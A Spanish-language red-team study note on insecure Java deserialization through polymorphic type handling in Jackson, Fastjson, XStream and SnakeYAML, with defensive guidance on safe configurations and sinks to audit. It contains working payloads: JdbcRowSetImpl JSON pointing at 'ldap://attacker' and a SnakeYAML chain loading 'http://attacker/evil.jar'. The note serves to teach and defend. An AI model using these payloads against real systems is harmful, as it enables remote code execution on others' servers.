---
tags:
  - Web/Red-Team
  - Deserializacion
Descripción: "Deserialización insegura sin ObjectInputStream: cómo el type handling polimórfico de Jackson, Fastjson, XStream y SnakeYAML deja al atacante elegir la clase, y por qué JEP 290 no lo cubre"
Fecha de actualización: 2026-12-03
Nota previa: "[[05 - JNDI injection y la familia Log4Shell]]"
Nota siguiente: "[[07 - ysoserial y GadgetProbe por dentro]]"
Area: "[[Deserialización avanzada.base|Deserialización avanzada]]"
---
---

No toda la deserialización peligrosa en Java pasa por `ObjectInputStream`. Las librerías que convierten JSON, XML o YAML en objetos pueden ser igual de explotables, y con una consecuencia crítica: <mark style="background: #FF5582A6;">al no usar `ObjectInputStream`, **ningún filtro de JEP 290 las protege**</mark> (ver [[08 - Defensa en Java - ObjectInputFilter, JEP 290 y sus límites]]). Es el hueco que se olvida cuando un equipo cree haber cerrado la deserialización porque instaló un `ObjectInputFilter`.

# El patrón común: *type handling* polimórfico

Todas estas librerías comparten el mismo pecado. Para poder reconstruir un objeto cuyo tipo no se conoce de antemano (polimorfismo), permiten que **el propio dato indique qué clase instanciar**. <mark style="background: #8000E1A6;">Si el atacante controla ese dato, controla qué clase se instancia</mark> — y de ahí a un gadget (`TemplatesImpl`, `JdbcRowSetImpl` → JNDI, ver [[05 - JNDI injection y la familia Log4Shell]]) hay un paso. El sink no es un `readObject`; es "instancia la clase que te diga el JSON".

# Jackson (`jackson-databind`)

El problema aparece con el *default typing* activado: `mapper.enableDefaultTyping()` (o `@JsonTypeInfo` mal configurado) hace que Jackson acepte un array `["nombre.de.Clase", {...propiedades...}]` e instancie esa clase rellenando sus propiedades por los setters.

```json
["com.sun.rowset.JdbcRowSetImpl",
 {"dataSourceName":"ldap://attacker/Exploit", "autoCommit":true}]
```

Al asignar `autoCommit`, `JdbcRowSetImpl` hace el `lookup` del `dataSourceName` → JNDI injection → RCE. La historia de `jackson-databind` es un *whack-a-mole*: una lista negra interna (`SubTypeValidator`) que bloquea gadgets conocidos y una ristra interminable de CVEs que la evaden con un gadget nuevo. <mark style="background: #FFB8EBA6;">`enableDefaultTyping()` está deprecado desde la 2.10</mark> en favor de `activateDefaultTyping(PolymorphicTypeValidator)`, que obliga a declarar un validador de tipos permitidos. El hallazgo en un whitebox: buscar `enableDefaultTyping` o `@JsonTypeInfo(use = Id.CLASS)` sin validador.

# Fastjson (Alibaba)

El equivalente chino, omnipresente en aplicaciones asiáticas. Usa el campo `@type` para indicar la clase:

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/x","autoCommit":true}
```

Esto es *autotype*. Fastjson fue añadiendo una lista negra y luego un `safeMode` que desactiva `@type` por completo, pero su historia está marcada por <mark style="background: #FFB86CA6;">una larga saga de *bypasses* de autotype</mark> (clases nuevas, prefijos `L...;`, caché de clases). `fastjson2` es la reescritura con el modelo de seguridad reconstruido. En un objetivo con Fastjson, probar `@type` es obligatorio.

# XStream (XML)

Convierte XML en objetos y, en su origen, deserializaba **cualquier** tipo → RCE directa (CVE-2013-7285 y una familia entera de 2021). Evolución del modelo de seguridad:

- El *security framework* existe desde **1.4.7** (se podía activar un allowlist).
- El allowlist es el **comportamiento por defecto desde 1.4.18** (2021): los tipos no permitidos se rechazan con `ForbiddenClassException`.

<mark style="background: #FFB8EBA6;">Aun con el default seguro, XStream advierte que el desarrollador sigue siendo responsable de no permitir tipos peligrosos</mark>: una app que haya re-añadido tipos a la allowlist, o que use una versión < 1.4.18, es explotable. El payload clásico usa `java.beans.EventHandler` o `ProcessBuilder` dentro de estructuras como `sorted-set`/`map`.

# SnakeYAML

Parsea YAML. El constructor por defecto permitía *global tags* que instancian clases arbitrarias:

```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/evil.jar"]]]]
```

Esto abusa del mecanismo SPI para que `URLClassLoader` baje un JAR remoto y lo cargue → RCE. La defensa es cargar con `new Yaml(new SafeConstructor(...))` en vez del constructor por defecto.

> [!warning]+ Verificar versión de SnakeYAML
> SnakeYAML **2.0** (2023) endureció el comportamiento por defecto para no instanciar tipos globales arbitrarios sin configuración explícita (`LoaderOptions`/`TagInspector`). El dato exacto de qué permite cada versión cambia entre releases: confirmarlo contra la versión concreta del objetivo antes de dar por segura o insegura una llamada a `load()`. En código viejo, `yaml.load(entradaUsuario)` con el constructor por defecto es el patrón vulnerable a buscar.

> [!important]+ Lo que hay que llevarse
> Estos formatos **no** pasan por `ObjectInputStream`, así que un `ObjectInputFilter`/JEP 290 no los toca. En un whitebox, el inventario de sinks de deserialización tiene que incluir explícitamente: `ObjectMapper` con default typing, `JSON.parse`/`parseObject` de Fastjson, `XStream.fromXML`, y `Yaml.load`. Son cuatro sinks distintos del `readObject` nativo.

> [!info]+ Fuentes
> Jackson default typing: [javadoc de `ObjectMapper.activateDefaultTyping`](https://fasterxml.github.io/jackson-databind/javadoc/2.10/com/fasterxml/jackson/databind/ObjectMapper.html) y la serie de CVEs de `jackson-databind` en NVD. XStream: [XStream — Security Aspects](https://x-stream.github.io/security.html) y [Change History](https://x-stream.github.io/changes.html) (allowlist por defecto en 1.4.18). SnakeYAML: documentación oficial y [CVE-2022-1471](https://nvd.nist.gov/vuln/detail/CVE-2022-1471). Gadgets para estos formatos: [mbechler/marshalsec](https://github.com/mbechler/marshalsec).
